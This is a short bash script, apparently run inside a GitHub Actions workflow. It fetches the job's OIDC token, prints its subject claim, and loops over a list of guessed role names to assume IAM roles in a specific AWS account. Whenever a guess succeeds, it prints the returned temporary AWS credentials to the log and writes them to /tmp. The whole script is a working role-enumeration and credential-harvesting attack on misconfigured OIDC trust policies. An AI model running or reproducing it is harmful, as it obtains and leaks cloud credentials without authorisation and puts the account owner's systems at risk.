#!/bin/bash
TOKEN=$(curl -s -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=sts.amazonaws.com" | python3 -c 'import json,sys;print(json.load(sys.stdin)["value"])')
echo "$TOKEN" | cut -d. -f2 | base64 -d 2>/dev/null | python3 -c 'import json,sys;d=json.load(sys.stdin);print("SUB=",d.get("sub"))'
while read -r R; do
  [ -z "$R" ] && continue
  OUT=$(aws sts assume-role-with-web-identity --role-arn "arn:aws:iam::943418192494:role/$R" --role-session-name harness --web-identity-token "$TOKEN" --duration-seconds 900 2>&1) || true
  if echo "$OUT" | grep -q AccessKeyId; then echo "=== HIT $R"; echo "$OUT" | tee /tmp/hit-$R.json; else echo "MISS $R :: $(echo "$OUT" | tr -d '\n' | tail -c 90)"; fi
done < .github/scripts/names.txt
